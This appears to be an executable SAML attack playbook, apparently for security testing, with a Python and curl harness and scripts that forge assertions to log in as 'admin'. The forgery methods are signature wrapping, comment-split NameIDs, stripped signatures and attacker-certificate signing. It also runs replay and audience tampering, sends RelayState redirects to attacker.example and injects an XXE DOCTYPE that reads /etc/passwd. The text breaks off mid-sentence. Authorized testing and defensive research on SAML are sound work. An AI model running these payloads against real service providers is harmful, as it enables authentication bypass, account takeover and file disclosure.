---
name: saml
category: protocols
description: Executable SAML testing procedure with flow capture and decode, signature-wrapping and canonicalization probes, replay and condition checks, RelayState abuse, a decision tree, false positives, the evidence bar and the platform handoff.
depends_on: [saml-security, xxe]
---

# SAML

SAML 2.0 is an XML assertion signed by an identity provider and consumed by a service provider.
The protocol is mature; the implementations are not. Almost every real SAML bug is a validation
disagreement: the SP verifies a signature but not the element it reads, accepts an assertion
signed for another audience, or lets the same assertion through twice. The attacker does not
break cryptography; the attacker makes two parsers disagree about one document.

This file is the executable procedure: capture the flow, build the forged artifact, submit it,
prove what the SP accepted. The deep validator decision table and the full XSW variant catalogue
are owned by `saml-security`; read it for the matrix and do not duplicate its catalogue here.
XML parser payloads are owned by `xxe`; this file only carries the SAML-specific delivery.

## Mechanism: the assumption that breaks

| Mechanism | The assumption that breaks | What you can see | First move |
|---|---|---|---|
| Enveloped signature over a canonicalized subtree | "Signature valid means the assertion I read was signed" | A moved or injected element is accepted while the reference still resolves | XSW construction (Test 4) |
| C14N round-trip | "The same document has the same bytes" | A comment, namespace or CDATA edit changes extraction but not the digest, or the reverse | Comment probes (Test 5) |
| Signature placement | "The response is signed, so its assertion is signed" | An unsigned assertion inside a signed response is accepted | Swap the assertion (Test 6) |
| Trust anchor | "The SP checks who signed, not that a signature exists" | An assertion signed with an attacker certificate is accepted | Attacker-signed assertion (Test 6) |
| Freshness window | "NotOnOrAfter is enforced" | The same response is accepted after expiry or inside a skew window | Replay ladder (Test 3) |
| InResponseTo binding | "Every response answers my request" | An unsolicited or IdP-initiated response is accepted | Drop InResponseTo (Test 7) |
| Audience and Recipient | "The assertion is for this SP and this ACS" | An assertion for SP-A is accepted by SP-B | Cross-SP forward (Test 7) |
| Optional-element gate | "Validation is always on" | Removing the optional field skips a check entirely | Remove the field (vendor-020) |
| NameID normalization | "One NameID maps to one account" | Two different NameID values resolve to the same local user | NameID probe (Test 10) |
| Attribute trust | "Roles come from the IdP" | An attribute value the IdP never sent is honoured | Attribute mutation (Test 10) |
| RelayState | "RelayState is an opaque return path" | A post-assertion redirect leaves for an attacker origin | RelayState matrix (Test 9) |
| Binding and encoding | "What the SP decodes is what I sent" | URL-safe base64, deflate or whitespace changes reach the parser | Re-encode (Test 8) |

## Ownership and boundary

This class owns four verdicts: whether the SP trusts an assertion it should not, which identity
that assertion produces, which check is missing, and the replay or cross-SP delivery that proves
it. It owns XSW, replay, signature trust and placement, condition and audience acceptance,
RelayState abuse, and post-assertion session handling.

It does not own, and must not be reported as this class: XML external entities (an `xxe`
finding; SAML is the delivery path); an open redirect alone (RelayState matters when it carries
the assertion, a code or a token, or lands after authentication); JWT or session internals
(`authentication-jwt`, `sso-security`); CSRF on the ACS alone; IdP-side account takeover.

## Attack surface

**Components and bindings**

- IdP issues assertions; SP consumes them and creates the local session; the ACS endpoint
  receives `SAMLResponse`.
- Assertions carry NameID, conditions, authentication and attribute statements.
- HTTP-POST is the editable binding and the preferred attack surface; HTTP-Redirect carries a
  deflated request and is useful for request-side tampering; Artifact and SOAP use a separate
  request cycle.

**Endpoints to inventory**

- Login initiation: `/saml/login`, `/sso/saml`, `/auth/saml`, `/SAML2/SSO/Redirect`
- ACS: `/saml/acs`, `/saml/callback`, `/saml/consume`, `/SAML2/SSO/POST`, `/adfs/ls/`
- Metadata: `/saml/metadata`, `/saml/metadata.xml`, `/saml2/metadata`, `/auth/saml/metadata`,
  `/sso/metadata`, `/.well-known/saml-metadata`
- SLO: `/saml/logout`, `/saml/slo`, `/SAML2/SLO`
- IdP metadata URL from SP configuration, and the provider SSO endpoint (Okta, Entra, ADFS,
  OneLogin, Shibboleth)

**Fields to target**

- Subject NameID: the identity the SP creates a session for.
- Conditions: NotBefore, NotOnOrAfter, AudienceRestriction, ProxyRestriction.
- SubjectConfirmationData: Recipient (ACS URL), InResponseTo (request ID), NotOnOrAfter.
- AuthnStatement: authentication method, session index, session expiry.
- AttributeStatement: roles, groups, email, department, tenant, custom claims.

SP metadata gives the Entity ID, ACS URL, bindings, NameID format, SP certificate and
`WantAssertionsSigned`, which reveals whether the assertion or only the response must be signed
and chooses half the tests.

## Discovery signals

| Signal | Where to find it | Why it matters |
|---|---|---|
| `SAMLResponse` in a POST body, base64 XML | Proxy history, browser form | The editable artifact this class attacks |
| `SAMLRequest` with `RelayState` in a query string | Redirect to the IdP host | HTTP-Redirect binding; deflate and request tampering |
| `/saml`, `/sso`, `/acs`, `/SAML2`, `/adfs` paths | Sitemap, JS bundles, login links | Endpoint inventory |
| Metadata naming `AssertionConsumerService` | `/saml/metadata` | ACS URL, bindings, certificate, `WantAssertionsSigned` |
| Redirect to `*.okta.com`, `*.onelogin.com`, `login.microsoftonline.com` | Browser navigation | IdP type and version family |
| `Invalid signature`, `Audience`, `NotOnOrAfter`, `SAMLException`, `opensaml`, `spring-security-saml` | Rejection page or log | Which check failed and which library answered |
| Auto-submitting form with hidden `SAMLResponse` | Post-login page source | POST binding, XML directly editable |
| Portal tile that goes straight to an authenticated page | IdP app dashboard | IdP-initiated (unsolicited) assertion path |

## Required probe matrix (completion gate)

A SAML SP is tested only when every row has a verdict with evidence, positive or negative. A
signature that rejects everything is not a tested flow.

| Probe | Artifact | Control | What a positive proves |
|---|---|---|---|
| `baseline` | Captured response resubmitted unchanged | Fresh session per attempt | Capture valid, harness works |
| `replay` | Same response later, new session | Same-minute replay | Freshness or ID tracking missing |
| `xsw` | Forged assertion in a decoy position | Untouched document | SP reads a different element than it verifies |
| `c14n` | Comment, CDATA or namespace edit | Same edit outside the signature | Canonicalization and extraction disagree |
| `placement` | Unsigned assertion in a signed response | Both signed | Only the envelope is verified |
| `trust` | Assertion signed with attacker certificate | Original assertion | No IdP certificate pinning |
| `conditions` | Expired or future-dated assertion | In-window assertion | Time validation absent or lenient |
| `audience` | Assertion for SP-A sent to SP-B | Same SP | Audience and Recipient unchecked |
| `inresponse` | Response with InResponseTo removed | Matching value | Unsolicited responses accepted |
| `parser` | DOCTYPE or entity in the response | Same document without DOCTYPE | Parser runs before or beside verification |
| `relaystate` | Attacker origin in RelayState | Local path | Post-assertion redirect controlled |
| `nameid` | Comment-split or normalized NameID | Exact captured value | Identity extraction inconsistent |

## Decision tree

```text
captured SAMLResponse decoded to XML
|-- signature present, and it covers the Assertion
|   |-- resubmit unchanged: does a session appear
|   |   +-- yes -> baseline works; replay ladder (Test 3), then XSW (Test 4)
|   |-- rejected with a time or ID error -> freshness enforced
|   |   +-- try the skew window (2-5 min) and the ID-reuse error text
|   +-- replay accepted -> assertion-ID cache missing: report with timestamps
|-- signature covers only the Response envelope
|   |-- assertion unsigned inside -> replace assertion (Test 6), then conditions (Test 7)
|   +-- assertion also signed -> two signatures; find which one the SP checks
|-- signature covers the Assertion, but canonicalization is suspect
|   |-- edit a comment or namespace inside the signed element
|   |   +-- accepted and identity changed -> C14N differential (Test 5)
|   +-- rejected with "invalid signature" -> the signature does cover that range
|-- attacker certificate accepted -> trust anchor missing (Test 6)
|   +-- set conditions, NameID and attributes freely (Test 7, Test 10)
|-- rejected for an unknown reason
|   |-- read the error text and the body on 3xx (synack-017)
|   |-- try POST vs redirect binding, content types and base64 variants (Test 8)
|   +-- IdP-initiated unsolicited response with no InResponseTo (Test 7)
+-- all variants rejected
    +-- document the negative per probe row; do not file "SAML is secure"
```

## Probe harness

Save once. Every python block below starts with `exec(open("/tmp/saml_probe.py").read())`.
Standard library only.

```bash
cat > /tmp/saml_probe.py <<'PY'
import base64, http.cookiejar, os, re, urllib.error, urllib.parse, urllib.request, zlib
BASE = os.environ.get("OBS_BASE", "https://target.example")
UA = {"User-Agent": os.environ.get("UA", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36")}

def opener():
    return urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))

def req(op, url, data=None, headers=None, method=None, timeout=20):
    r = urllib.request.Request(url, data=data, headers=dict(UA, **(headers or {})), method=method)
    try:
        with op.open(r, timeout=timeout) as resp:
            return resp.status, dict(resp.headers), resp.read()
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers or {}), e.read()

def get(op, path):
    return req(op, BASE + path)

def post_form(op, path, form):
    return req(op, BASE + path, urllib.parse.urlencode(form).encode(),
               {"Content-Type": "application/x-www-form-urlencoded"}, "POST")

def b64d(s):
    s = urllib.parse.unquote(s.strip()).replace("-", "+").replace("_", "/")
    return base64.b64decode(s + "=" * (-len(s) % 4))

def b64e(b):
    return base64.b64encode(b if isinstance(b, bytes) else b.encode()).decode()

def inflate(b):
    for w in (-15, 15, 47):
        try:
            return zlib.decompress(b, w)
        except zlib.error:
            pass
    raise ValueError("not a deflate stream")

def tags(xml, name):
    return re.findall(r"<%s\b[^>]*>.*?</%s>" % (name, name), xml, re.S)

def first(xml, name):
    found = tags(xml, name)
    return found[0] if found else ""

def submit(op, xml, path="/saml/acs", relay="/home"):
    code, hdrs, body = post_form(op, path, {"SAMLResponse": b64e(xml), "RelayState": relay})
    print("submit status=%s len=%d set-cookie=%s loc=%s"
          % (code, len(body), bool(hdrs.get("Set-Cookie")), hdrs.get("Location", "")))
    return code, hdrs, body

def save(name, data):
    p = "/tmp/saml_" + name
    open(p, "wb").write(data if isinstance(data, bytes) else data.encode())
    print("saved", p, len(data))
    return p

def identity(op):
    code, hdrs, body = get(op, "/")
    print("home status=%s markers=%s" % (code, re.findall(
        r"(?i)(admin|logout|sign out|dashboard|email)", body.decode("utf-8", "replace"))[:6]))

def decode_flow(path="/tmp/saml_flow.html"):
    raw = open(path, "rb").read().decode("utf-8", "replace")
    for name in ("SAMLResponse", "SAMLRequest"):
        m = re.search(r'name="%s"\s+value="([^"]+)"' % name, raw)
        if not m:
            continue
        b = b64d(m.group(1))
        xml = b if name == "SAMLResponse" else inflate(b)
        save(name + ".xml", xml)
        return xml.decode("utf-8", "replace")
    return ""
PY
```

## Test 1: Metadata, endpoint and binding inventory

Fetch every candidate metadata path. A 200 with XML is the map; a 200 with HTML is a login
redirect, not metadata.

```bash
T=https://target.example
for p in /saml/metadata /saml/metadata.xml /saml2/metadata /auth/saml/metadata /sso/metadata \
         /.well-known/saml-metadata /SAML2/metadata /adfs/metadata; do
  printf '%-30s ' "$p"
  curl -sS -o /tmp/saml_meta.xml -D /tmp/saml_meta.h \
    -w 'status=%{http_code} len=%{size_download} ct=%{content_type}\n' "$T$p"
  grep -iE '^content-type|^location' /tmp/saml_meta.h | tr '\n' ' '; echo
done
```

```python
python3 - <<'PY'
exec(open("/tmp/saml_probe.py").read())
import xml.etree.ElementTree as ET
raw = open("/tmp/saml_meta.xml", "rb").read()
root = ET.fromstring(raw)
for el in root.iter():
    t = el.tag.rsplit("}", 1)[-1]
    if t in ("AssertionConsumerService", "SingleLogoutService", "SingleSignOnService"):
        print(t, el.attrib.get("Binding", "").rsplit(":", 1)[-1], el.attrib.get("Location", ""))
print("want-assertions-signed:", raw.count(b'WantAssertionsSigned="true"'))
PY
```

Record ACS URL, bindings and `WantAssertionsSigned`. If metadata is absent, the login redirect
and the captured POST give the same facts.

## Test 2: Capture, decode, and identify the element that is consumed

Capture the flow once. The goal is three facts: which element carries the signature, which
element the SP reads identity from, and which reference URI the signature resolves.

```bash
T=https://target.example
rm -f /tmp/saml.jar
curl -sS -c /tmp/saml.jar -b /tmp/saml.jar -D /tmp/saml_login.h -o /tmp/saml_flow.html \
  "$T/saml/login"
grep -iE '^location|^set-cookie' /tmp/saml_login.h
# complete authentication at the IdP, export the auto-submitting form page as
# /tmp/saml_flow.html, then decode it:
python3 - <<'PY'
exec(open("/tmp/saml_probe.py").read())
xml = decode_flow()
print("responses:", len(tags(xml, "Response")), "assertions:", len(tags(xml, "Assertion")),
      "signatures:", len(tags(xml, "Signature")))
print("reference-uri:", re.findall(r'Reference\s+URI="([^"]+)"', first(xml, "Signature")))
print("nameid:", re.findall(r"<saml:NameID[^>]*>([^<]+)<", xml)[:2])
print("signed-assertion:", int("<Signature>" in first(xml, "Assertion")))
PY
```

Resubmit the untouched response in a fresh jar: the baseline every later test compares against.
If the baseline fails, the flow is session-bound; recapture per attempt instead of concluding the
SP is hardened.

```bash
base64 < /tmp/saml_SAMLResponse.xml | tr -d '\n' > /tmp/saml_base.b64
curl -sS -i -c /tmp/saml_b.jar -b /tmp/saml_b.jar \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "SAMLResponse@/tmp/saml_base.b64" \
  --data-urlencode "RelayState=/home" "$T/saml/acs"
```

## Test 3: Replay and the freshness window

Replay is the cheapest real SAML bug: no XML editing, no key. Resubmit the exact capture in a new
session, then inside the window the SP tolerates.

```bash
T=https://target.example
# fresh jar per attempt: session-bound replay and global replay are different findings
for wait in 0 60 300 900 3600; do
  sleep "$wait"
  rm -f /tmp/saml_r.jar
  printf 'T+%-5s ' "$wait"
  curl -sS -o /tmp/saml_r.out -D /tmp/saml_r.h -w 'status=%{http_code} len=%{size_download} ' \
    -c /tmp/saml_r.jar -b /tmp/saml_r.jar \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data-urlencode "SAMLResponse@/tmp/saml_base.b64" "$T/saml/acs"
  grep -icE 'error|invalid|expired|replay|already' /tmp/saml_r.out
done
```

A second ladder holds the cookie constant: same jar, same response, twice. Twice in the same
session is the assertion-ID cache; two sessions is the freshness check. Test the skew window
explicitly: an SP that allows 5 minutes of clock skew accepts a replay 4 minutes after expiry.

```python
python3 - <<'PY'
exec(open("/tmp/saml_probe.py").read())
xml = open("/tmp/saml_SAMLResponse.xml").read()
print("notonorafter:", re.findall(r'NotOnOrAfter="([^"]+)"', xml))
print("assertion-id:", re.findall(r'<saml:Assertion[^>]*ID="([^"]+)"', xml))
print("inresponse:  ", re.findall(r'InResponseTo="([^"]+)"', xml))
op = opener()
print("first :", submit(op, xml)[0])
print("second:", submit(op, xml)[0])
PY
```

Report replay as this class only when a session or a protected page comes back. A 200 on the ACS
that renders the login page again is not a replay.

## Test 4: XML signature wrapping

The SP verifies a signature over one element and reads identity from another. Build several
placements, submit each in a fresh session, compare to baseline. Text-level edits are required:
re-serializing with an XML library rewrites namespaces and breaks the signature.

```python
python3 - <<'PY'
exec(open("/tmp/saml_probe.py").read())
xml = open("/tmp/saml_SAMLResponse.xml").read()
resp, assert_, sig = first(xml, "Response"), first(xml, "Assertion"), first(xml, "Signature")
forged = re.sub(r"<saml:NameID[^>]*>.*?</saml:NameID>",
                '<saml:NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:emailAddress">'
                "admin@target.example</saml:NameID>", assert_, count=1, flags=re.S)
forged = re.sub(r'ID="[^"]+"', 'ID="forged"', forged, count=1)
forged = re.sub(r"<saml:AttributeValue>.*?</saml:AttributeValue>",
                "<saml:AttributeValue>admin</saml:AttributeValue>", forged, count=1, flags=re.S)
variants = {}
# S1: forged first child, signed second; SP takes the first
variants["xsw_s1"] = resp.replace(assert_, forged + "\n" + assert_, 1)
# S2: signed first, forged last; SP takes the last
variants["xsw_s2"] = resp.replace(assert_, assert_ + "\n" + forged, 1)
# S3: signed assertion hidden in Advice of the forged assertion
variants["xsw_s3"] = resp.replace(assert_, forged.replace(
    "</saml:Assertion>", "<saml:Advice>" + assert_ + "</saml:Advice></saml:Assertion>", 1), 1)
# S4: nested Response holds the signed assertion, outer Response the forged one
variants["xsw_s4"] = resp.replace(assert_, forged + "\n<Response>" + assert_ + "</Response>", 1)
for name, doc in variants.items():
    p = save(name + ".xml", doc)
    print(name, "assertions:", len(tags(doc, "Assertion")), "->", p)
PY
```

A toolkit such as SAMLRaider generates XSW1-XSW8; the shapes above find the common split.

```bash
T=https://target.example
for f in /tmp/saml_xsw_s*.xml; do
  n=$(basename "$f" .xml)
  base64 < "$f" | tr -d '\n' > "/tmp/$n.b64"
  rm -f /tmp/saml_x.jar
  printf '%-14s ' "$n"
  curl -sS -o "/tmp/$n.out" -D "/tmp/$n.h" -w 'status=%{http_code} len=%{size_download} ' \
    -c /tmp/saml_x.jar -b /tmp/saml_x.jar \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data-urlencode "SAMLResponse@/tmp/$n.b64" "$T/saml/acs"
  grep -ioE 'invalid signature|signature validation|audience|error' "/tmp/$n.out" \
    | sort -u | tr '\n' ','; echo
done
```

Positive: a forged-identity variant returns a session or a protected page where the baseline is
the only other input, and the signed assertion still sits in the document. Verify the identity
with the jar from that submission, never a different jar.

## Test 5: Canonicalization, comments and namespace differentials

Comments are the shortest C14N probe: some extractors strip them, others concatenate around them,
and the signature library may or may not include them in the canonical form.

```python
python3 - <<'PY'
exec(open("/tmp/saml_probe.py").read())
xml = open("/tmp/saml_SAMLResponse.xml").read()
nid = re.search(r"<saml:NameID[^>]*>[^<]*</saml:NameID>", xml).group(0)
value = re.sub(r"<[^>]+>", "", nid)
print("original NameID:", value)
variants = {
    "c_comment_split": nid.replace(value, "admin@target.example<!--x-->", 1),
    "c_comment_suffix": nid.replace(value, "admin<!--x-->@target.example", 1),
    "c_comment_empty": nid.replace(value, "admin@target.example<!---->.evil", 1),
    "c_cdata": nid.replace(value, "<![CDATA[" + value + "]]>", 1),
    "c_ns": xml.replace("<saml:Assertion", '<saml:Assertion xmlns:extra="urn:example:x"', 1),
}
for name, doc in variants.items():
    save(name + ".xml", doc)
    print(name, "len-delta:", len(doc) - len(xml))
PY
```

Submit each and prove which identity the session represents, using the same jar the ACS set.

```python
python3 - <<'PY'
exec(open("/tmp/saml_probe.py").read())
for name in ("c_comment_split", "c_comment_suffix", "c_comment_empty", "c_cdata", "c_ns"):
    op = opener()
    print(name, "submit:", submit(op, open("/tmp/saml_" + name + ".xml").read())[0])
    identity(op)
PY
```

Positive: the document is accepted and the session identity differs from the untouched flow
(normalization), or is accepted at all (C14N disagreement). A signature error means the signature
covers that byte range; a comment that changes nothing is a negative result, not a finding.

## Test 6: Signature placement and trust anchor

Does the SP verify the assertion it reads, or only the response envelope? Does it check who
signed, or merely that a valid signature exists?

```python
python3 - <<'PY'
exec(open("/tmp/saml_probe.py").read())
xml = open("/tmp/saml_SAMLResponse.xml").read()
resp, assert_, sig = first(xml, "Response"), first(xml, "Assertion"), first(xml, "Signature")
# P1: strip the assertion signature, keep the response signature
unsigned = re.sub(r"<(\w+:)?Signature\b.*?</(\w+:)?Signature>", "", assert_, count=1, flags=re.S)
save("p1_assertion_unsigned.xml", xml.replace(assert_, unsigned, 1))
# P2: strip the response signature, keep the assertion signature
save("p2_response_unsigned.xml", xml.replace(first(resp, "Signature"), "", 1))
# P3: attacker-signed template: remove the IdP signature so xmlsec1 can fill it
save("p3_template.xml", xml.replace(sig, "", 1))
print("nameid:", re.findall(r"<saml:NameID[^>]*>([^<]+)<", xml)[:2])
PY
```

Sign the template with a certificate you control. `xmlsec1` handles canonicalization correctly;
the openssl-only path is a fallback for plain-C14N SPs, so treat its failure as inconclusive.

```bash
openssl req -x509 -newkey rsa:2048 -nodes -keyout /tmp/atk.key -out /tmp/atk.crt \
  -days 2 -subj '/CN=idp.target.example' 2>/dev/null
# xmlsec1 path: insert a Signature template with the attacker cert in KeyInfo first
xmlsec1 --sign --privkey-pem /tmp/atk.key,/tmp/atk.crt \
  --id-attr:ID Assertion --output /tmp/saml_p3_signed.xml /tmp/saml_p3_template.xml
# openssl fallback: sign the exact canonical SignedInfo bytes, paste base64 into SignatureValue
openssl dgst -sha256 -sign /tmp/atk.key -out /tmp/sig.bin /tmp/signedinfo.xml
base64 -w0 /tmp/sig.bin
```

```bash
T=https://target.example
for n in p1_assertion_unsigned p2_response_unsigned p3_signed; do
  f="/tmp/saml_$n.xml"; [ -f "$f" ] || continue
  base64 < "$f" | tr -d '\n' > "/tmp/$n.b64"
  rm -f /tmp/saml_t.jar
  printf '%-24s ' "$n"
  curl -sS -o "/tmp/$n.out" -D "/tmp/$n.h" -w 'status=%{http_code} len=%{size_download} ' \
    -c /tmp/saml_t.jar -b /tmp/saml_t.jar \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data-urlencode "SAMLResponse@/tmp/$n.b64" "$T/saml/acs"
  grep -ioE 'invalid signature|signature|error|login' "/tmp/$n.out" | sort -u | tr '\n' ','; echo
done
```

P1 accepted means only the envelope is verified: combine with Test 7 for a complete bypass. P3
accepted means the SP trusts the certificate embedded in the message instead of a pinned IdP
certificate; test rollover too, since an SP that accepts the previous IdP certificate after
rotation is exploitable with that older key if it leaks.

## Test 7: Conditions, audience, recipient and the unsolicited path

These checks live in signed bytes, so run them on paths that reach validation without a
signature: the unsigned assertion from P1, the attacker-signed assertion from P3, or a genuine
assertion aimed at a different SP.

```python
python3 - <<'PY'
exec(open("/tmp/saml_probe.py").read())
xml = open("/tmp/saml_p1_assertion_unsigned.xml").read()   # or p3_signed
out = {
    "cond_no_conditions": re.sub(r"<saml:Conditions\b.*?</saml:Conditions>", "", xml, count=1, flags=re.S),
    "cond_past": re.sub(r'NotOnOrAfter="[^"]+"', 'NotOnOrAfter="2000-01-01T00:00:00Z"', xml, count=1),
    "cond_future": re.sub(r'NotBefore="[^"]+"', 'NotBefore="2099-01-01T00:00:00Z"', xml, count=1),
    "cond_audience_b": re.sub(r"<saml:Audience>[^<]+</saml:Audience>",
        "<saml:Audience>https://sp-b.example/saml/metadata</saml:Audience>", xml, count=1),
    "cond_recipient": re.sub(r'Recipient="[^"]+"', 'Recipient="https://attacker.example/acs"', xml, count=1),
    "cond_no_inresponse": re.sub(r'\s+InResponseTo="[^"]+"', "", xml, count=1),
}
for name, doc in out.items():
    save(name + ".xml", doc)
    op = opener()
    print(name, "submit:", submit(op, doc)[0])
    identity(op)
PY
```

Audience and recipient are also testable with a genuine assertion and no key: capture a response
for SP-A and POST it to SP-B's ACS. If both SPs share the IdP, this tests the audience check
directly.

```bash
B=https://sp-b.example
curl -sS -i -c /tmp/saml_xb.jar -b /tmp/saml_xb.jar \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "SAMLResponse@/tmp/saml_base.b64" "$B/saml/acs"
# IdP-initiated path: open the IdP app tile and capture the unsolicited POST it sends
```

IdP-initiated acceptance is normal in many products; it becomes this class when the response has
no InResponseTo and the SP creates a session for an assertion the user never requested, or when
it accepts a response whose `Destination` names another host.

## Test 8: Binding, encoding and parser probes

The encoding layer is not a security boundary, but it is where filters and naive validation
live. Re-encode the same document rather than writing new XML.

```bash
python3 - <<'PY'
exec(open("/tmp/saml_probe.py").read())
xml = open("/tmp/saml_SAMLResponse.xml").read().encode()
save("enc_urlsafe.b64", base64.urlsafe_b64encode(xml).decode().rstrip("="))
save("enc_ws.b64", " ".join(base64.b64encode(xml).decode()))
save("enc_double.b64", base64.b64encode(base64.b64encode(xml)).decode())
save("enc_doctype.b64", base64.b64encode(
    b'<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]>' + xml).decode())
PY
for n in enc_urlsafe enc_ws enc_double enc_doctype; do
  echo "--- $n"
  curl -sS -o /tmp/saml_enc.out -w 'post status=%{http_code} len=%{size_download}\n' \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data-urlencode "SAMLResponse@/tmp/saml_$n.b64" "$T/saml/acs"
done
for ct in 'text/xml' 'application/xml' 'multipart/form-data'; do
  printf '%-22s ' "$ct"
  curl -sS -o /dev/null -w 'status=%{http_code}\n' -H "Content-Type: $ct" \
    --data-urlencode "SAMLResponse@/tmp/saml_base.b64" "$T/saml/acs"
done
```

A re-encoded document accepted where the standard encoding was rejected means validation inspects
the encoded string, not the parsed document. A DOCTYPE that returns a parser error naming the
library, or resolves an entity, is an `xxe` finding delivered through SAML; Test 8 detects it
before signature logic hides it.

## Test 9: RelayState and post-assertion redirects

RelayState is an opaque return path, but implementations treat it as a redirect target. Use a
valid assertion so the redirect stage runs, and a fresh session per iteration because the
response may be single-use.

```bash
T=https://target.example
for rs in "/home" "https://attacker.example/cb" "//attacker.example/cb" \
          "/\\attacker.example" "%2F%2Fattacker.example" \
          "https://target.example@attacker.example/cb" "javascript:alert(1)" \
          "https:attacker.example"; do
  rm -f /tmp/saml_rs.jar
  printf '%-46s ' "$rs"
  curl -sS -o /tmp/saml_rs.out -D /tmp/saml_rs.h -w 'status=%{http_code} ' \
    -c /tmp/saml_rs.jar -b /tmp/saml_rs.jar \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data-urlencode "SAMLResponse@/tmp/saml_base.b64" \
    --data-urlencode "RelayState=$rs" "$T/saml/acs"
  grep -i '^location:' /tmp/saml_rs.h | tr -d '\r' | tr '\n' ' '; echo
done
```

Positive: the `Location` after a successful assertion points at the attacker origin. Escalate only
when the redirect carries something (a session cookie set on the way, a code, a token in query or
fragment) or happens after authentication; a bare open redirect on the ACS is another class. If
the ACS reflects RelayState into a page, test injection there too.

## Test 10: Session, NameID and attribute trust after the assertion

The assertion is only half the account. Test what the SP does with it and what survives.

```bash
T=https://target.example
# fixation: does the session id exist before authentication, and does it survive it
rm -f /tmp/saml_fix.jar
curl -sS -c /tmp/saml_fix.jar -o /dev/null "$T/saml/login"
grep -aE 'JSESSIONID|PHPSESSID|[[:space:]]session[[:space:]]' /tmp/saml_fix.jar \
  > /tmp/saml_before.txt
curl -sS -c /tmp/saml_fix.jar -b /tmp/saml_fix.jar -o /dev/null \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "SAMLResponse@/tmp/saml_base.b64" "$T/saml/acs"
grep -aE 'JSESSIONID|PHPSESSID|[[:space:]]session[[:space:]]' /tmp/saml_fix.jar \
  > /tmp/saml_after.txt
diff -q /tmp/saml_before.txt /tmp/saml_after.txt || echo "SESSION ID UNCHANGED ACROSS LOGIN"
# SLO: log out at the IdP, then use the SP session cookie; then test session lifetime
curl -sS -b /tmp/saml_fix.jar -o /tmp/saml_after_logout.html \
  -w 'sp-after-idp-logout=%{http_code}\n' "$T/account"
grep -icE 'logout|sign in|login' /tmp/saml_after_logout.html
```

NameID and attribute trust are tested by mutation on the path that reaches validation (P1 or P3).
Two collapse cases matter: a NameID with a comment or trailing space that normalizes to another
user's identifier, and an authorization attribute (role, tenant, department) the IdP never sent.

```python
python3 - <<'PY'
exec(open("/tmp/saml_probe.py").read())
xml = open("/tmp/saml_p1_assertion_unsigned.xml").read()
mut = {
    "nameid_comment": re.sub(r"(<saml:NameID[^>]*>)([^<]+)(</saml:NameID>)",
                             r"\1\2<!--x-->.admin\3", xml, count=1),
    "nameid_space": re.sub(r"(<saml:NameID[^>]*>)([^<]+)(</saml:NameID>)",
                           r"\1 \2 \3", xml, count=1),
    "attr_role": re.sub(r"<saml:AttributeValue>user</saml:AttributeValue>",
                        "<saml:AttributeValue>admin</saml:AttributeValue>", xml, count=1),
    "attr_tenant": re.sub(r"<saml:AttributeValue>tenant-a</saml:AttributeValue>",
                          "<saml:AttributeValue>tenant-b</saml:AttributeValue>", xml, count=1),
}
for name, doc in mut.items():
    save(name + ".xml", doc)
    op = opener()
    print(name, "submit:", submit(op, doc)[0])
    identity(op)
PY
```

Cross-tenant forwarding: capture an assertion for tenant A, submit it to tenant B's ACS, and
prove which tenant's data the session reads; positive when the other tenant's protected page
renders real data. A session timeout longer than assertion validity is also reportable.

## Test 11: Dual-parser double-parse (REXML verifies, Nokogiri consumes)

Relationship: `saml-security` owns the validator decision table and XSW catalogue; this test
is the executable double-parse probe, kept here beside Test 8's single-parser probes.
Source: bb-mindsets ep116 Delta A (PortSwigger research via podcast digest; no live
exploitation in-episode, so below is the technique shape, not a worked live payload).

Two parsers plus a string round-trip is the discrepancy surface: one library verifies
the signature, a second library re-parses the re-serialised string and consumes the
attributes. In the Ruby case named in the source, REXML verifies the signature and
Nokogiri consumes them — different parsers, different documents, one byte stream.

The round-trip primitive:

1. Place a double-quote inside a **single-quoted** attribute value. It is inert in
   pass 1, where the attribute is single-quoted.
2. On re-serialisation and reparse in pass 2, that attribute comes back
   **double-quoted**, so the embedded `"` now closes it.
3. Everything after the quote — typically a comment close plus attacker markup
   carrying a forged assertion — goes live in pass 2, while pass 1 already saw a
   validly signed, benign document. The signature pass and the consumption pass
   therefore read different assertions from the same bytes.

Two supporting legs:

- **Signature borrowing:** pass 1's valid signature need not be forged. A public
  signed WS-Federation metadata endpoint serves a legitimately signed document
  whose signature can be borrowed as the pass-1-valid input, customised with the
  single-quoted quote payload above.
- **`<!ATTLIST>` DOCTYPE re-pointing:** an `<!ATTLIST>` declaration in the DOCTYPE
  can re-point the `xmlns`/`dsig` attribute that REXML's XPath searches for,
  steering which element each parser selects as the signature or assertion. The
  two parsers then resolve the same document to different signed/consumed elements
  without any element moving. Attributes versus child elements is a further
  confusion axis on the same seam: what one parser reads as an attribute, the other
  may read as a child element.

This is distinct from Test 5 (one parser, canonicalisation disagreement) and Test 8
(one parser, DOCTYPE/entity handling): here the disagreement is between two parsers
joined by a re-serialisation round-trip, and the signature legitimately validates in
the pass that checks it.

```bash
T=https://target.example
# 0. fingerprint: does the SP stack name REXML/Nokogiri (Ruby) in error text,
#    headers, or gem fingerprints? No named stack, no Test 11 run.
grep -iE 'rexml|nokogiri' /tmp/saml_r.out /tmp/saml_meta.xml 2>/dev/null || true
# 1. shape check locally before submitting: re-serialise the candidate with the
#    target stack's own serializer (if available locally) and confirm the embedded
#    quote closes the attribute on reparse, exposing the trailing markup.
# 2. submit each forged round-trip variant in a fresh jar, as in Test 4:
#    baseline = untouched capture; positive = accepted AND session identity is the
#    pass-2 forged assertion, with the pass-1 signed bytes unchanged.
```

Positive bar (same as Test 4): a forged-identity variant returns a session or a
protected page proving the pass-2 identity, the pass-1 signature still validates,
and both pass documents are stored. A reparse that merely errors is a negative for
